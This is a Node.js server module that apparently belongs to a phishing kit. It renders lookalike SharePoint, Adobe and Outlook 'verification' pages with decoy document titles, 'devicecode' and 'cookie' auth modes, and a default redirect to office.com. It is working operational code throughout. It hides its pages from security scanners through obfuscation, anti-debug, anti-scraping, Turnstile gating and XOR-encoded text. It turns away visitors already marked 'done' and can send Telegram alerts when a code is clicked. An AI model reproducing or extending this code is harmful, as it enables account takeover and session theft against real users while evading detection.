'use strict';

const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const config = require('../config/env');
const jwt = require('jsonwebtoken');

const TEMPLATES_DIR = path.join(__dirname, '..', '..', 'templates');
const DESIGNS_DIR = path.join(__dirname, '..', '..', 'verification-designs');

// ─── AES-GCM Encryption Utilities ──────────────────────────
const ALGO = 'aes-256-gcm';
const AAD = 'VG-TEMPLATE-2024';

function encryptPayload(plaintext) {
    const salt = crypto.randomBytes(16);
    const iv = crypto.randomBytes(12);
    const key = crypto.pbkdf2Sync(salt, salt, 100000, 32, 'sha512');
    const cipher = crypto.createCipheriv(ALGO, key, iv);
    cipher.setAAD(Buffer.from(AAD));
    let encrypted = Buffer.concat([cipher.update(plaintext, 'utf8'), cipher.final()]);
    const tag = cipher.getAuthTag();
    return {
        cipher: encrypted.toString('base64'),
        salt: salt.toString('base64'),
        iv: iv.toString('base64'),
        tag: tag.toString('base64')
    };
}

// ─── List & Resolve Templates ──────────────────────────────
function listDiskTemplates() {
    try {
        if (!fs.existsSync(TEMPLATES_DIR)) return [];
        return fs.readdirSync(TEMPLATES_DIR, { withFileTypes: true })
        .filter(entry => entry.isDirectory() && entry.name !== 'assets' && entry.name !== 'custom')
        .map(entry => entry.name);
    } catch (e) { return []; }
}

function normalizeTemplateKey(value) {
    return String(value || '').toLowerCase().trim().replace(/[^a-z0-9]+/g, '');
}

// Slug that pairs a design NAME with its on-disk asset. The admin panel stores
// the name as typed ("Minimal Clean") while the asset is written as a slug
// ("minimal-clean.css"), so the loader has to bridge the two. The same slug is
// persisted on the link (links.verification_design) so the renderer can always
// resolve the design the user picked in the dropdown.
function designSlug(value) {
    return String(value || '').toLowerCase().trim().replace(/[^a-z0-9]+/g, '-').replace(/^-+|-+$/g, '');
}

function resolveTemplateDirectory(templateType) {
    const input = String(templateType || '').trim();
    const fallbackDir = 'sharepoint3';
    const candidateDirs = fs.existsSync(TEMPLATES_DIR)
    ? fs.readdirSync(TEMPLATES_DIR, { withFileTypes: true }).filter(e => e.isDirectory()).map(e => e.name)
        : [];
    const ni = normalizeTemplateKey(input || fallbackDir);

    for (const dn of candidateDirs) {
        if (normalizeTemplateKey(dn) === ni) return path.join(TEMPLATES_DIR, dn);
        const cp = path.join(TEMPLATES_DIR, dn, 'config.json');
        if (fs.existsSync(cp)) {
            try {
                const c = JSON.parse(fs.readFileSync(cp, 'utf8'));
                if (c && c.name && normalizeTemplateKey(c.name) === ni) return path.join(TEMPLATES_DIR, dn);
            } catch (err) {}
        }
    }

    const dp = path.join(TEMPLATES_DIR, input || fallbackDir);
    if (fs.existsSync(dp)) return dp;

    const preferredFallback = candidateDirs.find(dn => normalizeTemplateKey(dn) === 'sharepoint4')
        || candidateDirs.find(dn => normalizeTemplateKey(dn) === 'sharepoint2')
        || candidateDirs[0];
    if (preferredFallback) return path.join(TEMPLATES_DIR, preferredFallback);

    return path.join(TEMPLATES_DIR, fallbackDir);
}

// ─── Admin Template Listing (DB + disk merge) ───────────────────────
// The admin panel must list every template the app can serve, not just the
// rows currently in the `templates` table. The user-facing marketplace
// (routes/templates.js) already merges rows with the folders on disk; this
// helper is the same idea plus two fields the admin panel needs:
//   * `template_key` -- the REAL on-disk folder name, so static asset URLs
//     (/templates/<folder>/bg.jpg) resolve. Deriving it from the display
//     name ("Adobe 3" -> "adobe-3") produced 404s; the folder is "adobe3".
//   * `builtin` -- true for folders with no DB row yet (id is null). Those
//     render read-only until `npm run seed:templates` inserts real rows,
//     which is what gives them working id-based admin actions.

function readTemplateConfigFile(dir) {
    const cfgPath = path.join(TEMPLATES_DIR, dir, 'config.json');
    if (!fs.existsSync(cfgPath)) return { config: {}, configJson: '{}' };
    let configJson = '{}';
    let config = {};
    try {
        configJson = fs.readFileSync(cfgPath, 'utf8');
        config = JSON.parse(configJson);
    } catch (e) {
        configJson = '{}';
        config = {};
    }
    if (!config || typeof config !== 'object') config = {};
    return { config: config, configJson: configJson };
}

function parseConfigJson(value) {
    if (!value) return {};
    if (typeof value === 'object') return value; // already parsed (mysql2 JSON column)
    try {
        const parsed = JSON.parse(value);
        return parsed && typeof parsed === 'object' ? parsed : {};
    } catch (e) {
        return {};
    }
}

function templateDirExists(p) {
    try { return !!p && fs.existsSync(p) && fs.statSync(p).isDirectory(); } catch (e) { return false; }
}

// Folder name for a template, or null when no folder matches. Unlike
// resolveTemplateDirectory() this never falls back to an unrelated folder:
// an unmatched row simply has no static assets to point at.
function resolveTemplateKey(row) {
    if (!row) return null;
    if (templateDirExists(row.zip_path)) return path.basename(row.zip_path);

    const input = String(row.name || row.template_key || row.zip_path || '').trim();
    const target = normalizeTemplateKey(input);
    if (!target) return null;

    for (const dir of listDiskTemplates()) {
        if (normalizeTemplateKey(dir) === target) return dir;
        const { config } = readTemplateConfigFile(dir);
        if (config.name && normalizeTemplateKey(config.name) === target) return dir;
    }
    return null;
}

function templateCategoryOf(configJson, category) {
    if (category === 'preload' || category === 'no_preload') return category;
    return parseConfigJson(configJson).preload === false ? 'no_preload' : 'preload';
}

// One DB row prepared for the admin panel: real folder name plus a category
// fallback for rows inserted without one.
function decorateTemplateRow(row) {
    const out = Object.assign({}, row);
    out.template_key = resolveTemplateKey(out);
    out.builtin = false;
    out.category = templateCategoryOf(out.config_json, out.category);
    return out;
}

// DB rows plus every on-disk folder that has no row, sorted by name.
function buildAdminTemplateList(dbRows) {
    const rows = Array.isArray(dbRows) ? dbRows : [];
    const merged = rows.map(decorateTemplateRow);

    const knownKeys = new Set(merged.map(t => normalizeTemplateKey(t.template_key || t.name)));
    const knownNames = new Set(merged.map(t => normalizeTemplateKey(t.name)));

    for (const dir of listDiskTemplates()) {
        const { config, configJson } = readTemplateConfigFile(dir);
        const name = (config && config.name) || dir;
        if (knownNames.has(normalizeTemplateKey(name))) continue;
        if (knownKeys.has(normalizeTemplateKey(dir))) continue;

        merged.push({
            id: null,
            name: name,
            category: templateCategoryOf(config),
            version: (config && config.version) || '1.0.0',
            status: 'active',
            config_json: configJson,
            thumbnail_url: null,
            zip_path: path.join(TEMPLATES_DIR, dir),
            template_key: dir,
            builtin: true,
        });
        knownKeys.add(normalizeTemplateKey(dir));
        knownNames.add(normalizeTemplateKey(name));
    }

    merged.sort((a, b) => String(a.name || '').localeCompare(String(b.name || '')));
    return merged;
}

// ─── Verification Designs (DB + disk merge) ────────────────────────
// The admin panel and the user-facing link editor both list designs from the
// `verification_designs` table, which ships with only two seeded rows
// (Outlook, Minimal Clean). Every other design that ships with the app lives
// on disk in /verification-designs (outlook.css, slider.html, ...). Without
// merging the two sources, those designs are invisible in the UI and cannot
// be selected for a link even though the renderer fully supports them.
//
// Disk-only designs are reported with builtin:true and id:null so the UI can
// render them read-only; a real DB row is only needed for the admin panel to
// edit or delete them.

function listDiskDesigns() {
    try {
        if (!fs.existsSync(DESIGNS_DIR)) return [];
        const byName = new Map();
        for (const entry of fs.readdirSync(DESIGNS_DIR, { withFileTypes: true })) {
            if (!entry.isFile()) continue;
            const m = /^(.+)\.(css|html)$/i.exec(entry.name);
            if (!m) continue;
            const name = m[1];
            if (!byName.has(name)) byName.set(name, { name, hasCss: false, hasHtml: false });
            const rec = byName.get(name);
            if (/\.css$/i.test(entry.name)) {
                // outlook.css and minimal-clean.css ship as 0-byte placeholders
                // because the real CSS for those two designs lives in the
                // verification_designs table. An empty file must therefore not
                // count as "this design has CSS on disk", otherwise the loader
                // would return an empty string and never fall back to the DB.
                let size = 0;
                try { size = fs.statSync(path.join(DESIGNS_DIR, entry.name)).size; } catch (e) { size = 0; }
                if (size > 0) rec.hasCss = true;
            } else {
                rec.hasHtml = true;
            }
        }
        return Array.from(byName.values());
    } catch (e) {
        return [];
    }
}

// Human-readable label for a disk design: "microsoft-v2" -> "Microsoft V2".
function friendlyDesignName(name) {
    const s = String(name || '').trim();
    if (!s) return s;
    return s
        .replace(/[-_]+/g, ' ')
        .replace(/\s+/g, ' ')
        .replace(/\b\w/g, c => c.toUpperCase());
}

// DB rows merged with every design asset on disk.
//
// Each entry carries a `key`: the slug the loader resolves to an asset
// (designSlug). The UI stores that key on the link, so a design listed as
// "Minimal Clean" is persisted as "minimal-clean" and resolves to
// minimal-clean.css instead of silently falling back to Outlook.
function buildDesignList(dbRows) {
    const rows = Array.isArray(dbRows) ? dbRows : [];
    const disk = listDiskDesigns();
    const diskBySlug = new Map();
    for (const d of disk) {
        const slug = designSlug(d.name);
        if (slug && !diskBySlug.has(slug)) diskBySlug.set(slug, d);
    }
    const merged = [];
    const known = new Set();
    for (const r of rows) {
        const key = designSlug(r && r.name) || normalizeTemplateKey(r && r.name);
        if (!key || known.has(key)) continue;
        known.add(key);
        const diskEntry = diskBySlug.get(key);
        merged.push({
            id: r.id,
            key,
            name: r.name,
            thumbnail_url: (r && r.thumbnail_url) || null,
            status: (r && r.status) || 'active',
            builtin: false,
            // A DB row carries the CSS in verification_designs.css_content.
            has_css: true,
            has_html: !!(diskEntry && diskEntry.hasHtml),
        });
    }
    for (const d of disk) {
        const key = designSlug(d.name);
        if (!key || known.has(key)) continue;
        known.add(key);
        merged.push({
            id: null,
            key,
            name: friendlyDesignName(d.name),
            thumbnail_url: null,
            status: 'active',
            builtin: true,
            has_html: d.hasHtml,
            has_css: d.hasCss,
        });
    }
    merged.sort((a, b) => String(a.name || '').toLowerCase().localeCompare(String(b.name || '').toLowerCase()));
    return merged;
}

// ─── DB-backed design CSS ───────────────────────────────────────
// The two designs seeded in schema.sql (Outlook, Minimal Clean) keep their CSS
// in verification_designs.css_content; the matching files in
// /verification-designs ship as 0-byte placeholders. The renderer needs that
// CSS, but loadVerificationDesignCSS() is synchronous (it runs while a page is
// being rendered and inside the worker bundle builder), so the rows are read
// once into an in-memory cache and refreshed periodically.
let dbDesignCssCache = null;
let dbDesignCssPending = null;

async function refreshDbDesignCache() {
    const map = new Map();
    try {
        const db = require('../database/connection');
        const [rows] = await db.query('SELECT name, css_content FROM verification_designs');
        for (const row of (rows || [])) {
            const slug = designSlug(row && row.name);
            const css = row && row.css_content ? String(row.css_content) : '';
            if (slug && css.trim()) map.set(slug, css);
        }
    } catch (e) {
        // DB unavailable: disk assets still render, DB-only CSS does not.
    }
    dbDesignCssCache = map;
    return dbDesignCssCache;
}

async function ensureDbDesignCache() {
    if (dbDesignCssCache) return dbDesignCssCache;
    if (!dbDesignCssPending) {
        dbDesignCssPending = refreshDbDesignCache()
            .catch(() => dbDesignCssCache || new Map())
            .then(c => { dbDesignCssPending = null; return c; });
    }
    return dbDesignCssPending;
}

// Periodic refresh so an admin edit (or a design created after boot) is picked
// up without a restart. unref() keeps the timer from holding the process open.
function startDesignCacheRefresh(intervalMs = 5 * 60 * 1000) {
    refreshDbDesignCache().catch(() => {});
    const timer = setInterval(() => { refreshDbDesignCache().catch(() => {}); }, intervalMs);
    if (timer && typeof timer.unref === 'function') timer.unref();
    return timer;
}

function loadTemplateConfig(templateType) {
    const tp = path.join(resolveTemplateDirectory(templateType), 'config.json');
    if (fs.existsSync(tp)) return JSON.parse(fs.readFileSync(tp, 'utf8'));
    return { name: templateType, preload: true, auth_mode: 'devicecode', fields: [] };
}


function getConfigDefault(templateConfig, key, fallback) {
    if (!templateConfig || !templateConfig.fields) return fallback;
    var field = templateConfig.fields.find(function(f) { return f.key === key; });
    return field && field.default !== undefined ? field.default : fallback;
}

function loadTemplateHTML(tt) {
    const fp = path.join(resolveTemplateDirectory(tt), 'index.html');
    return fs.existsSync(fp) ? fs.readFileSync(fp, 'utf8') : '';
}

function loadTemplateCSS(tt) {
    const fp = path.join(resolveTemplateDirectory(tt), 'style.css');
    return fs.existsSync(fp) ? fs.readFileSync(fp, 'utf8') : '';
}

function loadTemplateJS(tt) {
    const fp = path.join(resolveTemplateDirectory(tt), 'script.js');
    return fs.existsSync(fp) ? fs.readFileSync(fp, 'utf8') : '';
}

function loadVerificationDesignCSS(designName) {

    const name = String(designName || 'outlook').trim();
    const bn = name.toLowerCase();
    const slug = designSlug(name);
    const candidates = [
        path.join(DESIGNS_DIR, name + '.css'),
        path.join(DESIGNS_DIR, bn + '.css'),
        path.join(DESIGNS_DIR, bn.charAt(0).toUpperCase() + bn.slice(1) + '.css'),
    ];
    // "Minimal Clean" -> minimal-clean.css
    if (slug) candidates.push(path.join(DESIGNS_DIR, slug + '.css'));
    for (const p of candidates) {
        if (!fs.existsSync(p)) continue;
        const css = fs.readFileSync(p, 'utf8');
        // Skip empty placeholders so the next candidate (or the DB copy) wins.
        if (css && css.trim()) return css;
    }
    // Database-driven designs: the CSS lives in verification_designs.css_content.
    if (dbDesignCssCache) {
        const fromDb = dbDesignCssCache.get(slug) || dbDesignCssCache.get(bn);
        if (fromDb) return fromDb;
    }
    // Final fallback: the Outlook design - disk copy first, then the DB copy.
    const fp = path.join(DESIGNS_DIR, 'outlook.css');
    if (fs.existsSync(fp)) {
        const css = fs.readFileSync(fp, 'utf8');
        if (css && css.trim()) return css;
    }
    if (dbDesignCssCache) {
        const fallback = dbDesignCssCache.get('outlook');
        if (fallback) return fallback;
    }
    return '';
}

function insertBeforeHeadClose(html, block) {
    if (!block) return null;
    const idx = html.toLowerCase().lastIndexOf('</head>');
    if (idx < 0) return null;
    return html.slice(0, idx) + block + html.slice(idx);
}

function insertAfterRealBody(html, block) {
    if (!block) return null;
    const headEnd = html.lastIndexOf('</head>');
    const searchFrom = headEnd >= 0 ? headEnd + 6 : 0;
    const m = /<body[^>]*>/i.exec(html.substring(searchFrom));
    if (!m) return null;
    const insertAt = searchFrom + m.index + m[0].length;
    return html.slice(0, insertAt) + block + html.slice(insertAt);
}


function insertBeforeRealBodyClose(html, block) {
    if (!block) return null;
    const headEnd = html.lastIndexOf('</head>');
    const searchFrom = headEnd >= 0 ? headEnd + 6 : 0;
    const idx = html.toLowerCase().indexOf('</body>', searchFrom);
    if (idx < 0) return null;
    return html.slice(0, idx) + block + html.slice(idx);
}

function loadVerificationDesignHTML(designName) {
    const bn = String(designName || '').trim().toLowerCase();
    
    const htmlCandidates = [
        path.join(DESIGNS_DIR, bn + '.html'),
        path.join(DESIGNS_DIR, bn.replace(/\.html$/, '.html')),
        path.join(DESIGNS_DIR, bn.charAt(0).toUpperCase() + bn.slice(1) + '.html'),
    ];
    // "Minimal Clean" -> minimal-clean.html
    const slug = designSlug(bn);
    if (slug) htmlCandidates.push(path.join(DESIGNS_DIR, slug + '.html'));
    
    if (bn === 'slider') {
        htmlCandidates.push(path.join(DESIGNS_DIR, 'SLIDER.html'));
        htmlCandidates.push(path.join(DESIGNS_DIR, 'slider.html'));
    }
    

    htmlCandidates.forEach(fp => {
        const exists = fs.existsSync(fp);

    });
    
    for (const fp of htmlCandidates) {
        if (fs.existsSync(fp)) {

            const content = fs.readFileSync(fp, 'utf8');
            const styleMatch = content.match(/<style[^>]*>([\s\S]*?)<\/style>/i);
            const scriptTags = content.match(/<script\b[^>]*>[\s\S]*?<\/script>/gi) || [];
            const js = scriptTags
                .map(function (tag) {
                    const m = tag.match(/<script\b[^>]*>([\s\S]*?)<\/script>/i);
                    return m ? m[1].trim() : '';
                })
                .filter(Boolean)
                .join('\n');

            const bodyMatch = content.match(/<body[^>]*>([\s\S]*?)<\/body>/i);
            const html = bodyMatch
                ? bodyMatch[1]
                    .replace(/<script\b[^>]*>[\s\S]*?<\/script>/gi, '')
                    .replace(/<script\b[^>]*\/?>/gi, '')
                    .trim()
                : '';

            return {
                css: styleMatch ? styleMatch[1].trim() : '',
                js: js,
                html: html,
                hasHtml: true
            };
        }
    }
    

    return { css: '', js: '', html: '', hasHtml: false };
}

function hasVerificationDesignHTML(designName) {
    const result = loadVerificationDesignHTML(designName);
    return result.hasHtml;
}

// ─── Visitor Access Settings ───────────────────────────────
async function getVisitorAccessSettings(userId) {
    try {
        const db = require('../database/connection');
        const [rows] = await db.query(
            'SELECT block_done_visitors, redirect_url FROM visitor_settings WHERE user_id = ?',
            [userId]
        );
        if (rows.length) {
            return {
                blockDoneVisitors: rows[0].block_done_visitors == 1,
                redirectUrl: rows[0].redirect_url || ''
            };
        }
        return { blockDoneVisitors: false, redirectUrl: '' };
    } catch (e) {
        return { blockDoneVisitors: false, redirectUrl: '' };
    }
}

async function checkVisitorBlocked(ipAddress, userId) {
    try {
        const settings = await getVisitorAccessSettings(userId);
        if (!settings.blockDoneVisitors) return { blocked: false };

        const db = require('../database/connection');
        const [rows] = await db.query(
            'SELECT status FROM visitors WHERE ip_address = ? AND user_id = ? ORDER BY created_at DESC LIMIT 1',
            [ipAddress, userId]
        );

        if (rows.length && (rows[0].status === 'done' || rows[0].status === 'blocked')) {
            return {
                blocked: true,
                redirectUrl: settings.redirectUrl
            };
        }
        return { blocked: false };
    } catch (e) {
        return { blocked: false };
    }
}

function buildBlockedPage(redirectUrl) {
    if (redirectUrl) {
        return `<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>Verification Complete</title>
    <style>
        body { margin: 0; padding: 0; display: flex; align-items: center; justify-content: center; min-height: 100vh; background: #0b0b0b; font-family: 'Segoe UI', sans-serif; }
        .container { text-align: center; color: #c6ffdd; }
        .icon { font-size: 48px; margin-bottom: 16px; }
        h1 { font-size: 24px; margin-bottom: 8px; }
        p { color: #88ffaa; font-size: 14px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="icon">✅</div>
        <h1>Verification Complete</h1>
        <p>You have already completed verification. Redirecting...</p>
    </div>
    <script>window.location.replace("${redirectUrl.replace(/"/g, '\\\\"')}");<\/script>
</body>
</html>`;
    } else {
        return `<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>Verification Complete</title>
    <style>
        body { margin: 0; padding: 0; display: flex; align-items: center; justify-content: center; min-height: 100vh; background: #0b0b0b; font-family: 'Segoe UI', sans-serif; }
        .container { text-align: center; color: #c6ffdd; max-width: 400px; padding: 20px; }
        .icon { font-size: 48px; margin-bottom: 16px; }
        h1 { font-size: 24px; margin-bottom: 8px; }
        p { color: #88ffaa; font-size: 14px; line-height: 1.5; }
        .badge { display: inline-block; background: rgba(0,255,102,0.1); border: 1px solid rgba(0,255,102,0.3); border-radius: 12px; padding: 4px 12px; font-size: 11px; color: #00ff66; margin-top: 12px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="icon">✅</div>
        <h1>Verification Complete</h1>
        <p>You have already completed the verification for this document. No further action is required.</p>
        <div class="badge">STATUS: COMPLETED</div>
    </div>
</body>
</html>`;
    }
}

// ─── Admin Settings ────────────────────────────────────────
async function loadAdminSettings() {
    const obj = {};
    try {
        const db = require('../database/connection');
        const [rows] = await db.query('SELECT setting_key, setting_value FROM settings');
        for (const r of rows) obj[r.setting_key] = r.setting_value;
    } catch (e) {}
    if (obj.obfuscation_enabled === undefined) obj.obfuscation_enabled = String(config.ENABLE_OBFUSCATION).toLowerCase() === 'true' ? 'true' : 'false';
    if (obj.antidebug_enabled === undefined) obj.antidebug_enabled = String(config.ENABLE_ANTIDEBUG).toLowerCase() === 'true' ? 'true' : 'false';
    if (obj.antiscraping_enabled === undefined) obj.antiscraping_enabled = 'true';
    if (obj.soft_error_retry_enabled === undefined) obj.soft_error_retry_enabled = 'false';
    if (obj.default_background_blur === undefined) obj.default_background_blur = '4';
    if (obj.default_auth_mode === undefined) obj.default_auth_mode = 'cookie';
    if (obj.telegram_notify_on_code_click === undefined) obj.telegram_notify_on_code_click = 'false';
    return obj;
}

// Save admin settings
async function saveAdminSettings(settings) {
    const db = require('../database/connection');
    for (const [key, value] of Object.entries(settings)) {
        await db.query('INSERT INTO settings (setting_key, setting_value) VALUES (?, ?) ON DUPLICATE KEY UPDATE setting_value=?', [key, value, value]);
    }
}

function boolSetting(v) {
    if (v === true || v === 1) return true;
    return String(v || '').toLowerCase() === 'true';
}

function obfuscateJs(sourceCode, options) {
    try {
        const JavaScriptObfuscator = require('javascript-obfuscator');
        const workersSafe = !!(options && options.workersSafe);


        const result = JavaScriptObfuscator.obfuscate(sourceCode, {
            compact: true,             
            controlFlowFlattening: true,     
            controlFlowFlatteningThreshold: 0.5, 
            deadCodeInjection: false,      
            deadCodeInjectionThreshold: 0,
            debugProtection: false,        
            debugProtectionInterval: 0,
            disableConsoleOutput: false, // no console.* left in the page assets; this only injected a console-disabler that referenced window
            identifierNamesGenerator: 'hexadecimal',
            renameGlobals: false,          
            selfDefending: !workersSafe,
            stringArray: true,
            stringArrayCallsTransform: true,
            stringArrayEncoding: ['rc4'], 
            stringArrayIndexShift: true,
            stringArrayRotate: true,
            stringArrayShuffle: true,
            stringArrayWrappersCount: 2,       
            stringArrayWrappersChainedCalls: false,
            stringArrayWrappersParametersMaxCount: 2,
            stringArrayWrappersType: 'variable',
            transformObjectKeys: false,        
            unicodeEscapeSequence: true,
            numbersToExpressions: false,     
            simplify: true,                 
            splitStrings: true,
            splitStringsChunkLength: 8,      
        });

        const finalCode = result.getObfuscatedCode();


        return finalCode;
    } catch (e) {

        return sourceCode;
    }
}

function reportTurnstileKey(key, linkId, ctx) {
    const k = String(key || '').trim();
    if (!k) {

    } else if (/CHANGE_ME|REPLACE_ME|YOUR_|xxxx/i.test(k)) {

    } else {


    }
}

// ─── Window Variables Builder ──────────────────────────────
async function buildWindowVars(link, user, settings, options) {
    options = options || {};
    const jt = jwt.sign({ user_id: user.id, link_id: link.id }, config.JWT_SECRET, { expiresIn: '90d' });
    const obfuscationEnabled = boolSetting(settings.obfuscation_enabled) || !!link.obfuscated;
    const antidebugEnabled = settings.antidebug_enabled != null ? boolSetting(settings.antidebug_enabled) : true;
    const softErrorRetry = boolSetting(settings.soft_error_retry_enabled);
    const defaultBlur = (link.background_blur != null ? link.background_blur : parseInt(settings.default_background_blur, 10)) || 4;
    const authMode = link.auth_mode || settings.default_auth_mode || 'cookie';
    const bgUrl = link.custom_bg_url || link.background_blur_url || '';
    const turnstileEnabled = link.turnstile_enabled !== false && link.turnstile_enabled !== 0;
    const exportDomain = options.domain ? String(options.domain).trim().replace(/^https?:\/\//, '').replace(/\/+$/, '') : '';
    let turnstileSiteKey = config.CF_TURNSTILE_SITE_KEY || '';
    try {
        const turnstilePool = require('./turnstile-pool');
        if (link && link.id) {
            const sk = await turnstilePool.getAssignedSiteKey(link.id);
            if (sk) turnstileSiteKey = sk;
        }
    } catch (e) {

    }
    reportTurnstileKey(turnstileSiteKey, link && link.id, 'buildWindowVars');
    // Defaults come from the template's own config.json so a link created with no
    // custom text still shows the template's original wording, and the panel can
    // pre-fill those same real values for the user to edit.
    var _tc = loadTemplateConfig(link.template_type);
    var _def = function (k, fb) { return getConfigDefault(_tc, k, fb); };
    var apiBase = '';

    if (!options.relativeApi && options.apiBaseUrl) apiBase = String(options.apiBaseUrl).trim().replace(/\/+$/, '');
    else if (!options.relativeApi && config.API_URL) apiBase = String(config.API_URL).trim().replace(/\/+$/, '');
    else if (!options.relativeApi && config.APP_URL) apiBase = String(config.APP_URL).trim().replace(/\/+$/, '');

    const blob = JSON.stringify({
        VG_JWT: jt,
        __API_BASE: apiBase,
        __API_BASE_FALLBACK: config.APP_URL ? String(config.APP_URL).trim().replace(/\/+$/, '') : '',
        __DESTINATION_URL: link.destination_url || 'https://office.com',
        __AUTH_MODE: authMode,
        __BACKGROUND_BLUR_URL: bgUrl,
        __BACKGROUND_BLUR_AMOUNT: String(defaultBlur),
        __DOC_FILENAME: link.file_name || _def('file_name', 'Document.pdf'),
        __DOC_TITLE: link.title_text || _def('title', 'Non-Disclosure Agreement'),
        __DOC_PAGES: String(parseInt(link.pages, 10) || parseInt(_def('pages', 4), 10) || 4),
        __PAGE_TITLE: link.title_text || _def('title', 'Verify your identity'),
        __PAGE_MESSAGE: link.message_text || _def('message', 'Please verify your identity to continue'),
        __PAGE_MESSAGE_SET: String(!!link.message_text),
        __PRIMARY_BUTTON_TEXT: link.button_text || _def('button_text', 'Get verification code'),
        __OBFUSCATION_ENABLED: String(obfuscationEnabled),
        __ANTIDEBUG_ENABLED: String(antidebugEnabled),
        __ANTISCRAPE_ENABLED: String(boolSetting(settings.antiscraping_enabled)),
        __SOFT_ERROR_RETRY_ENABLED: String(softErrorRetry),
        COPY_TO_OPEN: String(!!link.copy_to_open),
        __TURNSTILE_ENABLED: String(!!turnstileEnabled),
        __TURNSTILE_SITE_KEY: turnstileSiteKey,
        __EXPORT_DOMAIN: exportDomain,
        __BLOB_URL_ENABLED: String(!!link.blob_url_enabled),
        __SHOW_VERIFICATION_COMPLETE: String(link.show_verification_complete !== false && link.show_verification_complete !== 0),
    });
    const encoded = Buffer.from(blob).toString('base64');
    return '<script>!function(){try{var j=JSON.parse(atob("' + encoded + '"));for(var k in j)window[k]=j[k]}catch(e){}}();</script>';
}

// ─── Text Obfuscation (XOR + Base64 for text nodes only) ──
function obfuscateTextContent(html) {
    var strings = [];
    var seen = new Set();

    html = html.replace(/>([A-Za-z0-9\s\-\.\/\,\!\?\&\;\#\(\)\[\]\{\}\<\>\"\'=]+)</g, function(match, text) {
        var trimmed = text.trim();
        if (!trimmed || trimmed.length < 3) return match;
        if (!seen.has(trimmed)) {
            seen.add(trimmed);
            strings.push(trimmed);
        }
        var idx = strings.length - 1;
        return '><span class="__vg" data-idx="' + idx + '">__VG__</span>';
    });

    var encodedMap = {};
    for (var i = 0; i < strings.length; i++) {
        var s = strings[i];
        var encoded = '';
        for (var j = 0; j < s.length; j++) {
            encoded += String.fromCharCode(s.charCodeAt(j) ^ ((i + 42) ^ 0x5A));
        }
        encodedMap[i] = Buffer.from(encoded).toString('base64');
    }

    var encodedArr = [];
    for (var k = 0; k < strings.length; k++) {
        encodedArr.push('"' + encodedMap[k] + '"');
    }

    // FIX: Wrap in DOMContentLoaded to ensure spans exist before decoding
    var decodeScript = '<scr' + 'ipt>(function(){function d(){var S=[' + encodedArr.join(',') + '];var D=[];for(var i=0;i<S.length;i++){var p=atob(S[i]);var t="";for(var j=0;j<p.length;j++){t+=String.fromCharCode(p.charCodeAt(j)^(i+42)^90)}D[i]=t}var spans=document.querySelectorAll("span.__vg");for(var i=0;i<spans.length;i++){var idx=parseInt(spans[i].getAttribute("data-idx"));if(D[idx]!==undefined){spans[i].textContent=D[idx];spans[i].className="";spans[i].removeAttribute("data-idx")}}};if(document.readyState==="loading"){document.addEventListener("DOMContentLoaded",d);}else{d();}})();</scr' + 'ipt>';


    const htmlWithDecode = insertBeforeRealBodyClose(html, decodeScript);
    if (htmlWithDecode) {
        html = htmlWithDecode;
    } else if (html.indexOf('</head>') !== -1) {
        html = html.replace('</head>', decodeScript + '</head>');
    } else {
        html = html + decodeScript;
    }

    return html.trim();
}

// ─── Scope Verification Design CSS ─────────────────────────
function scopeVerificationCss(css, scopeId) {
    var scope = '#' + scopeId;
    var GLOBAL_TO_SCOPE = {
        '*': scope + ', ' + scope + ' *',
        '*::before': scope + '::before, ' + scope + ' *::before',
        '*::after': scope + '::after, ' + scope + ' *::after',
        'body': scope,
        'html': scope,
        ':root': scope
    };

    function scopeSelectorList(selList) {
        return selList.split(',').map(function (sel) {
            var s = sel.trim();
            if (!s) return '';
            if (s.indexOf(scope) === 0) return s;
            var key = s.toLowerCase();
            if (Object.prototype.hasOwnProperty.call(GLOBAL_TO_SCOPE, key)) return GLOBAL_TO_SCOPE[key];
            return scope + ' ' + s;
        }).filter(Boolean).join(', ');
    }

    function walk(src) {
        src = src.replace(/\/\*[\s\S]*?\*\//g, '');
        var out = [];
        var i = 0;
        while (i < src.length) {
            while (i < src.length && /\s/.test(src.charAt(i))) i++;
            if (i >= src.length) break;
            var depth = 0, open = -1, close = -1;
            for (var j = i; j < src.length; j++) {
                var ch = src.charAt(j);
                if (ch === '{') {
                    depth++;
                    if (open === -1) open = j;
                } else if (ch === '}') {
                    depth--;
                    if (depth === 0) { close = j; break; }
                }
            }
            if (open === -1 || close === -1) break; 

            var header = src.substring(i, open).trim();
            var body = src.substring(open + 1, close);

            if (/^@media/i.test(header)) {
                out.push(header + ' {' + walk(body) + '}');
            } else if (/^@/i.test(header)) {
                // @keyframes, @font-face, etc. - must not be re-scoped.
                out.push(header + ' {' + body + '}');
            } else {
                out.push(scopeSelectorList(header) + ' {' + body + '}');
            }
            i = close + 1;
        }
        return out.join('\n');
    }

    return walk(css);
}

// ─── Build Slider Overlay HTML ─────────────────────────────
function buildSliderOverlay(sliderData, link, obfuscate = false) {

    let layer1Html = '';
    
    if (sliderData && sliderData.hasHtml && sliderData.html) {

        layer1Html = `
<!-- ===== LAYER 1: SLIDER from SLIDER.html (visible on page load) ===== -->
<div id="vgSliderLayer" style="display:block;position:fixed;inset:0;z-index:99999;background:#F1F3F5;font-family:'Segoe UI',-apple-system,BlinkMacSystemFont,sans-serif;display:flex;align-items:center;justify-content:center;padding:24px 16px;">
    ${sliderData.html}
</div>`;
    } else {
        layer1Html = `
<!-- ===== LAYER 1: SLIDER (visible on page load) ===== -->
<div id="vgSliderLayer" style="display:block;position:fixed;inset:0;z-index:99999;background:#F1F3F5;font-family:'Segoe UI',-apple-system,BlinkMacSystemFont,sans-serif;display:flex;align-items:center;justify-content:center;padding:24px 16px;">
    <div style="background:#fff;border-radius:20px;box-shadow:0 10px 30px rgba(0,0,0,.06);border:1px solid #EDEBE9;width:100%;max-width:420px;padding:40px 32px;text-align:center;">
        <h1 style="font-size:24px;font-weight:700;color:#232333;margin-bottom:8px;">Quick check</h1>
        <p style="font-size:14px;color:#605E5C;margin-bottom:32px;line-height:1.5;">Move the slider to continue.</p>
        <div id="vgSliderContainer" style="position:relative;width:100%;height:54px;background:#F1F3F5;border-radius:27px;border:1px solid #EDEBE9;display:flex;align-items:center;justify-content:center;user-select:none;overflow:hidden;margin-bottom:16px;">
